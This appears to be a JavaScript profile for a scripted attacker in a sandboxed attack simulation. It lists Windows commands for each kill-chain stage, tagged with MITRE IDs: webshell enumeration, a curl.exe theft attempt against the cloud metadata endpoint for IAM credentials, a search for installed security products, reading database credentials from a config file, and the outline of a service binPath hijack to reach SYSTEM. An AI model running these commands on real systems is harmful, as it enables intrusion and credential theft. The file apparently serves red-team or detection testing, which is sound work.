// Windows target profile for the deterministic (scripted) attacker.
//
// Same kill chain as ./linux.js, but the foothold is a Windows Server box
// (deploy/vm-windows/): the webshell runs commands through `cmd.exe /c`, so the
// discovery/credential/privesc commands are Windows-native. Selected via
// TARGET_OS=windows in ../config.js. See ./linux.js for the shape contract.
//
// Notes on the Windows specifics that show up here:
//   * privesc is the misconfigured `SiriusBackup` service (analog of the Linux
//     SUID-backup foothold): svc_tomcat can reconfigure + start it, and it runs
//     as LocalSystem — so hijacking its binPath yields SYSTEM (MITRE T1543.003).
//     `sc start` on a non-service binary returns error 1053, but the command
//     still executes when the SCM launches the process — that is the trick.
//   * the actual DB drain + PII exfil are built in ../scripted.js / ../tools.js
//     (OS-aware there), not in this profile.

import { PATHS } from "../config.js";

export default {
  name: "windows",

  execution: {
    stage: "Execution (T1059.003)",
    detail: "Running commands through the webshell (cmd.exe)",
    steps: [
      { label: "whoami", cmd: "whoami" },
      { label: "os", cmd: "ver" },
    ],
  },

  discovery: [
    {
      stage: "Discovery (T1082/T1033/T1016/T1087.001)",
      detail: "Enumerating the compromised Windows host",
      steps: [
        { label: "whoami", cmd: "whoami" },
        { label: "privileges", cmd: "whoami /priv" },
        { label: "groups", cmd: "whoami /groups" },
        { label: "hostname", cmd: "hostname" },
        { label: "os", cmd: 'systeminfo | findstr /B /C:"OS Name" /C:"OS Version"' },
        { label: "local users", cmd: "net user" },
        { label: "local admins", cmd: "net localgroup administrators" },
        { label: "processes", cmd: "tasklist" },
        { label: "interfaces", cmd: "ipconfig /all" },
        { label: "listening ports", cmd: "netstat -ano" },
        { label: "env (may leak secrets)", cmd: "set" },
      ],
    },
    {
      // Cloud metadata theft attempt — cross-platform target IP. On an on-prem
      // sandbox this simply times out; the outbound attempt is the signal.
      stage: "Credential Access — Cloud IMDS (T1552.005)",
      detail: "Trying to steal cloud credentials from 169.254.169.254",
      steps: [
        {
          label: "imds",
          cmd:
            'curl.exe -s -m 3 -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 300" & echo. & ' +
            "curl.exe -s -m 3 http://169.254.169.254/latest/meta-data/iam/security-credentials/ 2>&1",
        },
      ],
    },
  ],

  recon: [
    {
      stage: "Defense/Service Discovery (T1518.001/T1007)",
      detail: "Enumerating services + hunting a weak-permission service to abuse",
      steps: [
        {
          label: "security products",
          cmd: 'sc query type= service state= all | findstr /I "cortex cyserver traps sentinel defender crowdstrike"',
        },
        { label: "backup service config", cmd: "sc qc SiriusBackup" },
        { label: "backup service ACL", cmd: "sc sdshow SiriusBackup" },
      ],
    },
  ],

  credential: {
    stage: "Credential Access (T1552.001)",
    detail: "Reading DB credentials from the app config",
    steps: [{ label: "app config", cmd: `type ${PATHS.appProperties}` }],
  },

  privesc: {
    stage: "Privilege Escalation (T1543.003)",
    detail: "svc_tomcat -> SYSTEM by hijacking the misconfigured SiriusBackup service",
    // The inspect step is declarative; the actual escalate + SYSTEM proof is
    // driven by tools.js escalateWindowsSystem() (it needs a staged .bat, a
    // wait-for-STOPPED, and an Everyone-read grant so the low-priv webshell can
    // read the SYSTEM-written proof back — none of which fits a command string).
    steps: [{ label: "inspect backup service", cmd: "sc qc SiriusBackup" }],
  },
};
